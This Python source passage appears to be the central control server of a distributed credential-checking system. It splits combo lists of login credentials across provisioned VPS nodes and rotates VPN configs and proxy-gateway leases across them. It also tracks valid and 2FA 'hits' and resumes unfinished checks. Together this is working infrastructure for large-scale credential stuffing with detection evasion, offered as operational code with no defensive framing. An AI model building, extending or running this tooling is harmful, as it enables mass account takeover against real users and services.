        def _gw_req(method: str, path: str, payload: dict | None = None) -> tuple[int, dict]:
            import json as _json
            raw = _json.dumps(payload).encode("utf-8") if payload is not None else None
            hdrs = {"Authorization": f"Bearer {gw_tok}"}
            if raw is not None:
                hdrs["Content-Type"] = "application/json"
            req = urllib.request.Request(f"{gw_url}{path}", data=raw, headers=hdrs, method=method)
            try:
                with urllib.request.urlopen(req, timeout=5.0) as r:
                    return r.status, _json.loads(r.read().decode("utf-8", "replace"))
            except urllib.error.HTTPError as he:
                txt = he.read().decode("utf-8", "replace")
                try:
                    return he.code, _json.loads(txt)
                except Exception:
                    return he.code, {"ok": False, "error": txt[:120]}

        def _release_sync() -> dict:
            targets: list[str] = []
            if body.all:
                sc, st = _gw_req("GET", "/status")
                if sc != 200 or not isinstance(st, dict):
                    raise RuntimeError(f"Gateway /status HTTP {sc}")
                targets = [str(ls.get("lease_id") or "").strip() for ls in (st.get("leases") or []) if ls.get("lease_id")]
            else:
                targets = [lid]
            released_leases: list[str] = []
            released_slots = 0
            errors: list[str] = []
            for tid in targets:
                code, res = _gw_req("POST", "/release", {"lease_id": tid})
                if code == 200 and isinstance(res, dict) and res.get("ok"):
                    released_leases.append(tid)
                    released_slots += int(res.get("released") or 0)
                elif not body.all and code == 404:
                    raise KeyError(f"Unknown lease: {tid}")
                else:
                    err = res.get("error", f"HTTP {code}") if isinstance(res, dict) else f"HTTP {code}"
                    errors.append(f"{tid[:8]}: {err}")
            return {
                "ok": not errors or bool(released_leases),
                "released_leases": released_leases,
                "released_slots": released_slots,
                "errors": errors,
            }

        try:
            return await asyncio.to_thread(_release_sync)
        except KeyError as ke:
            raise HTTPException(status_code=404, detail=str(ke)) from ke
        except Exception as exc:
            raise HTTPException(status_code=502, detail=str(exc)[:160]) from exc

    @app.get("/api/v1/vpn/pool", dependencies=[Depends(require_ui_auth)])
    async def get_vpn_pool():
        pool = scan_vpn_folders(resolved_repo)
        return {
            "folders": {k: {"count": len(v["ovpns"]), "has_auth": bool(v["auth"])} for k, v in pool.items()},
            "total": sum(len(v["ovpns"]) for v in pool.values()),
        }

    async def _distribute_vpn_shards(vps_ids: list[str], folders: list[str] | None, sync_now: bool) -> dict:
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        by_id = {n["vps_id"]: n for n in nodes}
        unknown = [vid for vid in vps_ids if vid not in by_id]
        if unknown:
            raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
        busy = [
            vid for vid in vps_ids
            if by_id.get(vid, {}).get("effective_state") in ("RUNNING", "STARTING", "ROTATING")
        ]
        if busy:
            raise HTTPException(
                status_code=409,
                detail={"message": "Cannot distribute VPN to running nodes", "busy_nodes": busy},
            )
        try:
            pool = scan_vpn_folders(resolved_repo, folders or None)
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve))
        if not pool:
            raise HTTPException(status_code=400, detail="No .ovpn folders found")
        shards = interleave_and_shard(pool, vps_ids)
        vpn_dir = os.path.join(base_data, "vpn_pool")
        os.makedirs(vpn_dir, exist_ok=True)
        counts: dict[str, int] = {}
        for vid, entries in shards.items():
            bundle = await asyncio.to_thread(build_vpn_tarball, entries)
            with open(os.path.join(vpn_dir, f"{vid}.tar.gz"), "wb") as f:
                f.write(bundle)
            counts[vid] = len(entries)
            if sync_now:
                await _push_command_to_node(vid, "SYNC_VPN", {})
        return {"ok": True, "distributed": counts}

    @app.post("/api/v1/vpn/distribute", dependencies=[Depends(require_ui_auth)])
    async def distribute_vpn(body: VpnDistributeBody):
        return await _distribute_vpn_shards(body.vps_ids, body.folders, body.sync_now)

    @app.get("/api/v1/agent/vpn-bundle/{target_vps_id}")
    async def download_vpn_bundle(target_vps_id: str, vps_id: str = Depends(require_agent_auth)):
        if target_vps_id != vps_id:
            raise HTTPException(status_code=403, detail="Forbidden")
        fp = os.path.join(base_data, "vpn_pool", f"{vps_id}.tar.gz")
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="VPN bundle not prepared for this VPS")
        return FileResponse(fp, media_type="application/gzip")

    @app.post("/api/v1/jobs/dispatch", dependencies=[Depends(require_ui_auth)])
    async def dispatch_job(body: JobDispatchBody):
        dedup_ids = list(dict.fromkeys(body.vps_ids))
        if not dedup_ids:
            raise HTTPException(status_code=400, detail="No VPS selected")
        validated_args = _validate_checker_args(body.args)
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        by_id = {n["vps_id"]: n for n in nodes}
        unknown = [vid for vid in dedup_ids if vid not in by_id]
        if unknown:
            raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")

        local_path = (body.local_combo_path or "").strip().replace("\\", "/")
        if local_path:
            if (
                local_path.startswith(("/", "~"))
                or ".." in local_path.split("/")
                or any(c in local_path for c in ("\n", "\r", "\x00"))
            ):
                raise HTTPException(status_code=400, detail="Invalid local_combo_path")
            assignments = {vid: [local_path] for vid in dedup_ids}
            eff_mode = "local"
        elif body.mode == "per_vps":
            assignments = assign_per_vps({vid: body.per_vps_combos.get(vid, "") for vid in dedup_ids})
            if not any(assignments.get(vid) for vid in dedup_ids):
                raise HTTPException(status_code=400, detail="Per-VPS combo inputs are empty")
            eff_mode = body.mode
        else:
            lines = clean_combos(body.combo_text)
            if not lines:
                raise HTTPException(status_code=400, detail="Combo list is empty")
            weights = {
                vid: (1 if body.split_strategy == "even" else int((by_id.get(vid) or {}).get("default_workers") or 4))
                for vid in dedup_ids
            }
            assignments = split_combos(lines, weights)
            eff_mode = body.mode

        if body.distribute_vpn:
            await _distribute_vpn_shards(dedup_ids, body.vpn_folders, sync_now=False)

        w_raw = str(body.workers or "auto").strip().lower()
        if w_raw in ("0", "auto", ""):
            w_val = "auto"
        else:
            if not w_raw.isdigit() or not (1 <= int(w_raw) <= 30):
                raise HTTPException(status_code=400, detail="workers must be 'auto' or 1..30")
            w_val = str(int(w_raw))
        stem_src = body.filename or (os.path.basename(local_path) if local_path else "")
        stem = re.sub(r"[^A-Za-z0-9._-]+", "_", os.path.splitext(stem_src)[0]).strip("._-")[:40]
        pfx = stem[:24] if (stem and stem[0].isalnum() and not stem.startswith("manual_")) else "job"
        job_id = f"{pfx}_{int(time.time())}_{secrets.token_hex(3)}"
        assigned_vps = [vid for vid in dedup_ids if assignments.get(vid)]
        # Mark prior single-node/fully-covered RUNNING jobs as STOPPED cleanly when superseded by a new dispatch.
        assigned_set = set(assigned_vps)
        for pj in await db.list_jobs(limit=50):
            if pj.get("status") == "RUNNING":
                pj_vps = set(pj.get("vps_ids") or [])
                if pj_vps and pj_vps.issubset(assigned_set):
                    await db.set_job_status(pj["job_id"], "STOPPED")
        await db.create_job(
            job_id,
            eff_mode,
            {
                "vps_ids": assigned_vps,
                "args": validated_args,
                "workers": w_val,
                "two_tab": body.two_tab,
                "filename": stem,
                "local_combo_path": local_path,
            },
        )
        job_dir = os.path.join(base_data, "jobs", job_id)
        os.makedirs(job_dir, exist_ok=True)
        queued = []
        has_w_arg = any(a in ("--workers", "-w") or a.startswith(("--workers=", "-w=")) for a in validated_args)
        has_tt_arg = any(a in ("--two-tab", "--no-two-tab") for a in validated_args)
        for vid in dedup_ids:
            chunk = assignments.get(vid) or []
            if not chunk:
                continue
            await db.expire_unacked_commands(vid)
            args_list = list(validated_args)
            if not has_w_arg:
                args_list.extend(["--workers", w_val])
            if not has_tt_arg and body.two_tab is not None:
                args_list.append("--two-tab" if body.two_tab else "--no-two-tab")
            if local_path:
                start_payload = {
                    "job_id": job_id,
                    "output_name": stem,
                    "local_combo_path": local_path,
                    "sync_vpn": bool(body.distribute_vpn),
                    "args": args_list,
                }
            else:
                with open(os.path.join(job_dir, f"{vid}.txt"), "w", encoding="utf-8") as f:
                    f.write("\n".join(chunk) + "\n")
                vid_fn = str(body.per_vps_filenames.get(vid) or "").strip()
                vid_stem = re.sub(r"[^A-Za-z0-9._-]+", "_", os.path.splitext(vid_fn)[0]).strip("._-")[:40] if vid_fn else ""
                start_payload = {
                    "job_id": job_id,
                    "output_name": vid_stem or stem,
                    "combo_url": f"/api/v1/agent/combo/{job_id}/{vid}",
                    "sync_vpn": bool(body.distribute_vpn),
                    "args": args_list,
                }
            cmd = await _push_command_to_node(vid, "START", start_payload)
            queued.append(cmd)
        return {"ok": True, "job_id": job_id, "queued": queued}

    @app.get("/api/v1/agent/combo/{job_id}/{target_vps_id}")
    async def download_combo(job_id: str, target_vps_id: str, vps_id: str = Depends(require_agent_auth)):
        jid = _validate_safe_id(job_id, "job_id")
        if target_vps_id != vps_id:
            raise HTTPException(status_code=403, detail="Forbidden")
        fp = os.path.join(base_data, "jobs", jid, f"{vps_id}.txt")
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="Combo chunk not found")
        return FileResponse(fp, media_type="text/plain; charset=utf-8")

    @app.get("/api/v1/agent/restore-progress/{target_vps_id}")
    async def download_restore_progress(target_vps_id: str, vps_id: str = Depends(require_agent_auth)):
        _validate_safe_id(target_vps_id, "vps_id")
        if target_vps_id != vps_id:
            raise HTTPException(status_code=403, detail="Forbidden")
        fp = os.path.join(base_data, "restore_bundles", f"{vps_id}.zip")
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="Restore bundle not found")
        return FileResponse(fp, media_type="application/zip")

    @app.get("/api/v1/vps/provision/{vps_id}/logs", dependencies=[Depends(require_ui_auth)])
    async def get_provision_logs(vps_id: str):
        vid = _validate_safe_id(vps_id, "vps_id")
        st = prov_jobs.get(vid)
        if st is None:
            return {"vps_id": vid, "status": "idle", "lines": []}
        return {"vps_id": vid, "status": st["status"], "lines": list(st["lines"])}

    async def _prepare_restore_bundle(vid: str, start_payload: dict | None) -> bool:
        last_jid = str((start_payload or {}).get("job_id") or "").strip()
        if last_jid and (not _VPS_ID_PAT.match(last_jid) or ".." in last_jid):
            last_jid = ""
        if not last_jid:
            for j in await db.list_jobs(limit=50):
                if vid in (j.get("vps_ids") or []):
                    cand = str(j.get("job_id") or "").strip()
                    if cand and _VPS_ID_PAT.match(cand) and ".." not in cand:
                        last_jid = cand
                        break
        folder_hint = str((start_payload or {}).get("output_name") or "").strip()
        if not folder_hint or not _VPS_ID_PAT.match(folder_hint) or ".." in folder_hint:
            folder_hint = last_jid

        valid_lines: list[str] = []
        if last_jid:
            valid_rows = await db.export_hits(last_jid, hit_type="VALID", dedup="none")
            valid_lines = [str(r.get("raw_line") or "").strip() for r in valid_rows if r.get("vps_id") == vid and str(r.get("raw_line") or "").strip()]

        def _build_zip_sync() -> bool:
            merged: dict[str, str] = {}
            vps_zip = os.path.join(base_data, "vps_outputs", f"{vid}.zip")
            vps_mtime = os.path.getmtime(vps_zip) if os.path.isfile(vps_zip) else 0.0
            if os.path.isfile(vps_zip):
                with contextlib.suppress(Exception):
                    with open(vps_zip, "rb") as fh:
                        merged.update(_validate_and_read_output_zip(fh.read(), entry_checker=_is_allowed_archive_entry))
            if last_jid and folder_hint:
                job_zip = os.path.join(base_data, "jobs", last_jid, "outputs", f"{vid}.zip")
                job_mtime = os.path.getmtime(job_zip) if os.path.isfile(job_zip) else 0.0
                if os.path.isfile(job_zip):
                    with contextlib.suppress(Exception):
                        with open(job_zip, "rb") as fh:
                            jp = _validate_and_read_output_zip(fh.read(), entry_checker=_is_allowed_output_entry)
                        for rel, txt in jp.items():
                            arc_k = f"{folder_hint}/{rel}"
                            if arc_k not in merged or job_mtime >= vps_mtime:
                                merged[arc_k] = txt
            if folder_hint and valid_lines:
                dk = f"{folder_hint}/.done_valid.txt"
                ex = [ln.strip() for ln in merged.get(dk, "").splitlines() if ln.strip()]
                seen = set(ex)
                add = [ln for ln in valid_lines if ln not in seen and not seen.add(ln)]
                if ex or add:
                    merged[dk] = "\n".join(ex + add) + "\n"
            if not merged:
                return False
            rdir = os.path.join(base_data, "restore_bundles")
            os.makedirs(rdir, exist_ok=True)
            dst = os.path.join(rdir, f"{vid}.zip")
            tmp = f"{dst}.tmp.{secrets.token_hex(4)}"
            with zipfile.ZipFile(tmp, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                for arc_k in sorted(merged.keys()):
                    zf.writestr(arc_k, merged[arc_k].encode("utf-8"))
            os.replace(tmp, dst)
            return True

        return await asyncio.to_thread(_build_zip_sync)

    async def _launch_ssh_provision(
        vid: str,
        body: ProvisionBody | ReplaceVpsBody,
        request: Request,
        *,
        replace_state: bool = False,
        auto_resume: bool = True,
    ) -> dict:
        mode = getattr(body, "mode", "ssh")
        if mode != "bootstrap" and not body.host.strip():
            raise HTTPException(status_code=400, detail="Host/IP required for SSH provisioning")
        prev_snap = await db.snapshot_node(vid)
        if replace_state and prev_snap is None:
            raise HTTPException(status_code=404, detail=f"Unknown VPS: {vid}")
        if (prov_jobs.get(vid) or {}).get("status") == "running":
            raise HTTPException(status_code=409, detail=f"Provision/replace already running for {vid}")

        raw_token = secrets.token_urlsafe(32)
        gw_pub_url, gw_pub_tok = _resolve_gw_cfg(loopback=False)
        eff_gw_url = (body.ufasproxy_url or gw_pub_url).strip()
        eff_gw_tok = (body.ufasproxy_token or gw_pub_tok).strip()
        induk_url = (body.induk_url or str(request.base_url)).rstrip("/")
        if not body.induk_url and eff_gw_url:
            import urllib.parse as _up
            ipr = _up.urlsplit(induk_url)
            gpr = _up.urlsplit(eff_gw_url)
            if ipr.hostname in ("127.0.0.1", "localhost", "::1") and gpr.hostname and gpr.hostname not in ("127.0.0.1", "localhost", "::1"):
                port_s = f":{ipr.port}" if ipr.port else ""
                induk_url = f"{ipr.scheme}://{gpr.hostname}{port_s}"
        eff_name = body.name.strip() or ((prev_snap or {}).get("name") or "") or vid
        if mode == "bootstrap":
            try:
                script = render_bootstrap_script(
                    induk_url, vid, raw_token, body.repo_url, body.pointer_url, eff_gw_url, eff_gw_tok,
                    tg_token=resolved_tg_tok, tg_chat_id=resolved_tg_chat,
                )
            except ValueError as ve:
                raise HTTPException(status_code=400, detail=str(ve))
            await db.register_node(vid, eff_name, 4, raw_token)
            return {"ok": True, "vps_id": vid, "agent_token": raw_token, "bootstrap_script": script}

        if len(prov_jobs) >= 64:
            for k in list(prov_jobs.keys())[:32]:
                if prov_jobs[k]["status"] != "running":
                    prov_jobs.pop(k, None)
        pstate = {"status": "running", "lines": []}
        prov_jobs[vid] = pstate

        async def _run_ssh_task() -> None:
            pre_created = [False]
            succeeded = [False]
            err_status = ["error"]

            async def _emit(line: str) -> None:
                pstate["lines"].append(line)
                if len(pstate["lines"]) > 250:
                    del pstate["lines"][:-250]
                await hub.broadcast_ui({"type": "provision_log", "vps_id": vid, "line": line})

            async def _pre_register(os_tag: str, bench: dict) -> None:
                if prev_snap is None:
                    pre_created[0] = True
                await db.register_node(
                    vid,
                    eff_name,
                    int((bench or {}).get("recommended_workers") or 4),
                    raw_token,
                    os_info=os_tag,
                    benchmark=bench or None,
                )

            try:
                await provision_via_ssh(
                    host=body.host.strip(),
                    port=body.port,
                    username=body.username.strip() or "root",
                    password=body.password or None,
                    private_key=body.private_key or None,
                    vps_id=vid,
                    token=raw_token,
                    induk_url=induk_url,
                    repo_url=body.repo_url,
                    pointer_url=body.pointer_url,
                    ufasproxy_url=eff_gw_url,
                    ufasproxy_token=eff_gw_tok,
                    tg_token=resolved_tg_tok,
                    tg_chat_id=resolved_tg_chat,
                    on_log=_emit,
                    on_ready=_pre_register,
                )
                if replace_state:
                    await db.expire_unacked_commands(vid, reason="replaced")
                    last_start = await db.get_last_start_payload(vid)
                    if await _prepare_restore_bundle(vid, last_start):
                        await _push_command_to_node(
                            vid,
                            "RESTORE_OUTPUTS",
                            {"restore_url": f"/api/v1/agent/restore-progress/{vid}", "full_restore": True},
                        )
                        await _emit(f"[{vid}] Restoring saved output/progress state...")
                    if auto_resume and last_start and last_start.get("job_id"):
                        jid_r = str(last_start["job_id"])
                        has_combo = bool(
                            last_start.get("local_combo_path")
                            or (_VPS_ID_PAT.match(jid_r) and ".." not in jid_r and os.path.isfile(os.path.join(base_data, "jobs", jid_r, f"{vid}.txt")))
                        )
                        if has_combo:
                            await _push_command_to_node(vid, "START", last_start)
                            await _emit(f"[{vid}] Auto-resuming job {jid_r}...")
                succeeded[0] = True
                await _broadcast_snapshot()
                await _emit(f"[{vid}] Ready")
                pstate["status"] = "ok"
            except UnsupportedOSError as oe:
                LOG.warning("Provision %s unsupported OS: %s", vid, oe)
                await _emit(f"[{vid}] ERROR: {oe}")
            except asyncio.CancelledError:
                err_status[0] = "error"
                raise
            except Exception as exc:
                LOG.warning("Provision %s failed: %s", vid, exc)
                await _emit(f"[{vid}] ERROR: {exc}")
            finally:
                if not succeeded[0]:
                    with contextlib.suppress(Exception):
                        if prev_snap is not None:
                            await db.restore_node(prev_snap)
                        elif pre_created[0]:
                            await db.delete_node(vid)
                        await _broadcast_snapshot()
                    pstate["status"] = err_status[0]

        task = asyncio.create_task(_run_ssh_task())
        ssh_tasks.add(task)
        task.add_done_callback(ssh_tasks.discard)
        return {"ok": True, "vps_id": vid, "agent_token": raw_token, "status": "REPLACING" if replace_state else "PROVISIONING"}

    @app.post("/api/v1/vps/provision", dependencies=[Depends(require_ui_auth)])
    async def provision_vps(body: ProvisionBody, request: Request):
        vid = _validate_safe_id(body.vps_id, "vps_id")
        return await _launch_ssh_provision(
            vid, body, request, replace_state=bool(body.replace_state), auto_resume=bool(body.auto_resume)
        )

    @app.post("/api/v1/vps/{vps_id}/replace", dependencies=[Depends(require_ui_auth)])
    async def replace_vps(vps_id: str, body: ReplaceVpsBody, request: Request):
        vid = _validate_safe_id(vps_id, "vps_id")
        return await _launch_ssh_provision(
            vid, body, request, replace_state=True, auto_resume=bool(body.auto_resume)
        )

    @app.get("/api/v1/system/backup", dependencies=[Depends(require_ui_auth)])
    async def download_backup():
        bundle = await export_induk_bundle(db, base_data)
        return Response(
            bundle,
            media_type="application/gzip",
            headers={"Content-Disposition": 'attachment; filename="induk-backup.tar.gz"'},
        )

    @app.post("/api/v1/system/restore", dependencies=[Depends(require_ui_auth)])
    async def upload_restore(bundle: UploadFile = File(...)):
        raw = await bundle.read()
        try:
            res = await restore_induk_bundle(raw, base_data, db)
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve))
        await _broadcast_snapshot()
        return res

    @app.get("/api/v1/vps/{vps_id}/remaining-combo", dependencies=[Depends(require_ui_auth)])
    async def get_vps_remaining_combo(vps_id: str, job_id: str = Query(default="")):
        vid = _validate_safe_id(vps_id, "vps_id")
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        if not any(n["vps_id"] == vid for n in nodes):
            raise HTTPException(status_code=404, detail=f"Unknown VPS: {vid}")

        req_jid = _validate_safe_id(job_id, "job_id") if job_id.strip() else ""
        jobs = await db.list_jobs(limit=100)
        jobs_dir = os.path.join(base_data, "jobs")
        target_jid = ""
        if req_jid:
            if os.path.isfile(os.path.join(jobs_dir, req_jid, f"{vid}.txt")):
                target_jid = req_jid
        else:
            for j in jobs:
                cand_jid = str(j.get("job_id") or "")
                assigned = j.get("vps_ids") or []
                has_txt = bool(cand_jid and os.path.isfile(os.path.join(jobs_dir, cand_jid, f"{vid}.txt")))
                if has_txt:
                    target_jid = cand_jid
                    break
                if vid in assigned:
                    raise HTTPException(
                        status_code=404,
                        detail=f"Latest job for {vid} ({cand_jid}) uses {j.get('mode') or 'local'} mode without an Induk combo file",
                    )
        if not target_jid:
            raise HTTPException(status_code=404, detail=f"No uploaded job combo found for {vid}")

        valid_rows = [r for r in await db.export_hits(target_jid, hit_type="VALID", dedup="none") if r.get("vps_id") == vid]
        otp_rows = [r for r in await db.export_hits(target_jid, hit_type="OTP", dedup="none") if r.get("vps_id") == vid]

        ozip = os.path.join(jobs_dir, target_jid, "outputs", f"{vid}.zip")
        async with _get_job_lock(target_jid):
            def _read_inputs() -> tuple[str, bytes | None]:
                with open(os.path.join(jobs_dir, target_jid, f"{vid}.txt"), "r", encoding="utf-8", errors="ignore") as fh:
                    c_raw = fh.read()
                z_raw = open(ozip, "rb").read() if os.path.isfile(ozip) else None
                return c_raw, z_raw

            combo_raw, zip_raw = await asyncio.to_thread(_read_inputs)

        def _compute() -> dict:
            done_texts: dict[str, str] = {}
            if zip_raw is not None:
                parsed = _validate_and_read_output_zip(zip_raw, entry_checker=_is_allowed_output_entry)
                for rel, txt in parsed.items():
                    if rel in ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", ".done_valid.txt"):
                        done_texts[rel] = txt
            if valid_rows:
                db_v = "\n".join(str(r.get("raw_line") or "") for r in valid_rows if r.get("raw_line"))
                done_texts["hit_valid.txt"] = (done_texts.get("hit_valid.txt", "") + "\n" + db_v).strip()
            if otp_rows:
                db_o = "\n".join(str(r.get("raw_line") or "") for r in otp_rows if r.get("raw_line"))
                done_texts["hit_2fa.txt"] = (done_texts.get("hit_2fa.txt", "") + "\n" + db_o).strip()

            done_keys = extract_done_keys_from_texts(done_texts)
            all_lines, remaining = filter_remaining_combos(combo_raw, done_keys)
            return {
                "ok": True,
                "vps_id": vid,
                "job_id": target_jid,
                "filename": f"remaining_{vid}.txt",
                "total": len(all_lines),
                "checked_known": len(all_lines) - len(remaining),
                "remaining_count": len(remaining),
                "combo_text": ("\n".join(remaining) + "\n") if remaining else "",
            }

        try:
            return await asyncio.to_thread(_compute)
        except Exception as exc:
            raise HTTPException(status_code=500, detail=f"Failed to read output {target_jid}/{vid}: {exc}") from exc

    @app.post("/api/v1/system/migrate-induk", dependencies=[Depends(require_ui_auth)])
    async def migrate_induk(body: MigrateIndukBody):
        new_url = body.new_induk_url.strip().rstrip("/")
        new_gw = body.new_ufasproxy_url.strip().rstrip("/")
        if not new_url and not new_gw:
            raise HTTPException(status_code=400, detail="new_induk_url or new_ufasproxy_url is required")
        for label, val in (("new_induk_url", new_url), ("new_ufasproxy_url", new_gw)):
            if not val:
                continue
            if any(ch.isspace() or ord(ch) < 32 for ch in val) or not val.startswith(("http://", "https://")):
                raise HTTPException(status_code=400, detail=f"{label} must be a valid http:// or https:// URL")
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        known = {n["vps_id"] for n in nodes}
        if body.vps_ids:
            targets = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
            unknown = [v for v in targets if v not in known]
            if unknown:
                raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
        else:
            targets = [n["vps_id"] for n in nodes]
        payload = {}
        if new_url:
            payload["new_induk_url"] = new_url
        if new_gw:
            payload["new_ufasproxy_url"] = new_gw
        queued = [await _push_command_to_node(vid, "SET_INDUK", payload) for vid in targets]
        return {"ok": True, "new_induk_url": new_url, "new_ufasproxy_url": new_gw, "queued": queued}

    static_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "static")
    if os.path.isdir(static_dir):
        app.mount("/static", StaticFiles(directory=static_dir), name="static")

        @app.get("/", include_in_schema=False)
        async def serve_index():
            return FileResponse(os.path.join(static_dir, "index.html"))

    @app.websocket("/ws/agent")
    async def ws_agent(ws: WebSocket):
        ip = ws.client.host if ws.client else "unknown"
        try:
            agent_limiter.check(ip)
        except HTTPException:
            await ws.close(code=4429)
            return
        tok = _bearer_token(ws.headers.get("authorization")) or ws.query_params.get("token", "")
        vps_id = await db.verify_agent_token(tok)
        if not vps_id:
            agent_limiter.record_fail(ip)
            await ws.close(code=4401)
            return
        agent_limiter.reset(ip)
        await ws.accept()
        old_ws = hub.agent_sockets.get(vps_id)
        if old_ws is not None and old_ws is not ws:
            with contextlib.suppress(Exception):
                await old_ws.close(code=4000)
        hub.agent_sockets[vps_id] = ws
        await db.touch_seen(vps_id, state="ONLINE")

        try:
            pending = await db.get_unacked_commands(vps_id)
            delivered_ids: list[str] = []
            for cmd in pending:
                await ws.send_json({"type": "command", "command": cmd})
                delivered_ids.append(cmd["cmd_id"])
            await db.mark_delivered(delivered_ids)

            await _broadcast_snapshot()

            while True:
                data = await ws.receive_json()
                if not isinstance(data, dict):
                    continue
                mtype = str(data.get("type") or "")
                if mtype == "telemetry":
                    await db.update_telemetry(vps_id, data)
                    await _broadcast_snapshot()
                elif mtype == "cmd_ack":
                    cmd_id = str(data.get("cmd_id") or "")
                    ok = bool(data.get("ok", True))
                    msg = str(data.get("message") or "")
                    await db.ack_command(vps_id, cmd_id, ok=ok, message=msg)
                    cmd_type = await db.get_command_type(vps_id, cmd_id)
                    await db.touch_seen(vps_id)
                    await hub.broadcast_ui({"type": "cmd_ack", "vps_id": vps_id, "cmd_id": cmd_id, "cmd_type": cmd_type, "ok": ok, "message": msg})
                elif mtype == "ping":
                    await db.touch_seen(vps_id)
                    await ws.send_json({"type": "pong", "ts": time.time()})
        except (WebSocketDisconnect, Exception):
            pass
        finally:
            if hub.agent_sockets.get(vps_id) is ws:
                hub.agent_sockets.pop(vps_id, None)
            with contextlib.suppress(RuntimeError, Exception):
                await _broadcast_snapshot()

    @app.websocket("/ws/ui")
    async def ws_ui(ws: WebSocket):
        ip = ws.client.host if ws.client else "unknown"
        try:
            limiter.check(ip)
        except HTTPException:
            await ws.close(code=4429)
            return
        ticket = ws.query_params.get("ticket", "")
        key = ws.headers.get("x-api-key") or ws.query_params.get("api_key", "")
        ticket_ok = bool(ticket and ws_tickets.pop(ticket, 0.0) > time.monotonic())
        key_ok = bool(resolved_key and key and hmac.compare_digest(key, resolved_key))
        if not (ticket_ok or key_ok):
            limiter.record_fail(ip)
            await ws.close(code=4401)
            return
        limiter.reset(ip)
        await ws.accept()
        hub.ui_sockets.add(ws)
        try:
            await ws.send_json(await _build_snapshot())
            while True:
                msg = await ws.receive_text()
                if msg == "ping":
                    await ws.send_json({"type": "pong"})
        except (WebSocketDisconnect, Exception):
            pass
        finally:
            hub.ui_sockets.discard(ws)

    return app


app = create_app()
